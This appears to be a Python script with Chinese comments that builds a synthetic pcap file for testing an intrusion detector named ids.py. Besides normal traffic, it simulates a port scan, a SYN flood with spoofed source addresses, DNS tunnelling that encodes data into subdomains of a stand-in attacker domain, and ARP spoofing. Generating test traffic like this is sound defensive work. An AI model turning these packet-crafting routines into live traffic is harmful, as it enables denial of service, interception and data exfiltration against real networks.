# 生成一份「混入了攻击」的抓包文件 sample.pcap，给 ids.py 练手（标准 pcap 格式，也能用 Wireshark 打开）
# 内容：正常网页访问和 DNS 查询 + 一次端口扫描 + 一次 SYN 洪水 + 一段 DNS 隧道 + 一次 ARP 欺骗
import base64, os, random, socket, struct

random.seed(7)
frames, t = [], 1_700_000_000.0
def mac(s): return bytes.fromhex(s.replace(":", ""))
GW_MAC, PC_MAC, EVIL_MAC = mac("02:00:00:00:00:01"), mac("02:00:00:00:00:10"), mac("02:00:00:00:00:66")

def add(frame, dt=0.01):
    global t; t += dt; frames.append((t, frame))

def ip_pkt(src, dst, proto, payload):
    return struct.pack("!BBHHHBBH4s4s", 0x45, 0, 20 + len(payload), 0, 0, 64, proto, 0,
                       socket.inet_aton(src), socket.inet_aton(dst)) + payload

def tcp(src, dst, sp, dp, flags, data=b""):
    seg = struct.pack("!HHIIBBHHH", sp, dp, 1, 1, 5 << 4, flags, 65535, 0, 0) + data
    add(PC_MAC + GW_MAC + b"\x08\x00" + ip_pkt(src, dst, 6, seg))

def dns(src, name):
    q = struct.pack("!HHHHHH", random.getrandbits(16), 0x0100, 1, 0, 0, 0)
    q += b"".join(bytes([len(p)]) + p.encode() for p in name.split(".")) + b"\0" + struct.pack("!HH", 16, 1)
    add(PC_MAC + GW_MAC + b"\x08\x00" + ip_pkt(src, "192.168.1.1", 17, struct.pack("!HHHH", 40000, 53, 8 + len(q), 0) + q))

def arp_reply(sender_mac, sender_ip, target_ip):
    body = struct.pack("!HHBBH", 1, 0x0800, 6, 4, 2) + sender_mac + socket.inet_aton(sender_ip) + PC_MAC + socket.inet_aton(target_ip)
    add(PC_MAC + sender_mac + b"\x08\x06" + body)

# 1) 正常流量：网关先正常应答 ARP，然后若干次网页访问和普通 DNS 查询
arp_reply(GW_MAC, "192.168.1.1", "192.168.1.10")
for i in range(30):
    dns("192.168.1.10", random.choice(["www.example.com", "api.github.com", "pypi.org", "cdn.jsdelivr.net"]))
    sp = 50000 + i
    for fl in (0x02, 0x12, 0x10):                       # 三次握手：SYN、SYN-ACK、ACK
        tcp("192.168.1.10", "93.184.216.34", sp, 443, fl)
    tcp("192.168.1.10", "93.184.216.34", sp, 443, 0x18, b"x" * 300)
    tcp("192.168.1.10", "93.184.216.34", sp, 443, 0x11)

# 2) 端口扫描：192.168.1.66 在 3 秒内对 192.168.1.20 的 300 个端口各发一个 SYN
for port in range(1, 301):
    tcp("192.168.1.66", "192.168.1.20", 61000, port, 0x02)

# 3) SYN 洪水：大量伪造源地址对 192.168.1.20:80 发 SYN，没有一个完成握手
for _ in range(400):
    tcp(f"10.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,254)}", "192.168.1.20",
        random.randint(1024, 65535), 80, 0x02)

# 4) DNS 隧道：把一份「文件」编码进一长串子域名里往外送
secret = os.urandom(1500)
chunks = base64.b32encode(secret).decode().rstrip("=").lower()
for i in range(0, len(chunks), 50):
    dns("192.168.1.30", f"{chunks[i:i+50]}.{i // 50}.t.evil-tunnel.example")

# 5) ARP 欺骗：攻击者反复宣称「192.168.1.1（网关）在我这台机器上」
for _ in range(5):
    arp_reply(EVIL_MAC, "192.168.1.1", "192.168.1.10")

with open("sample.pcap", "wb") as f:
    f.write(struct.pack("<IHHiIII", 0xA1B2C3D4, 2, 4, 0, 0, 65535, 1))     # pcap 全局头，链路类型 1 = 以太网
    for ts, fr in frames:
        f.write(struct.pack("<IIII", int(ts), int(ts % 1 * 1e6), len(fr), len(fr)) + fr)
print(f"已写入 sample.pcap，共 {len(frames)} 个包")
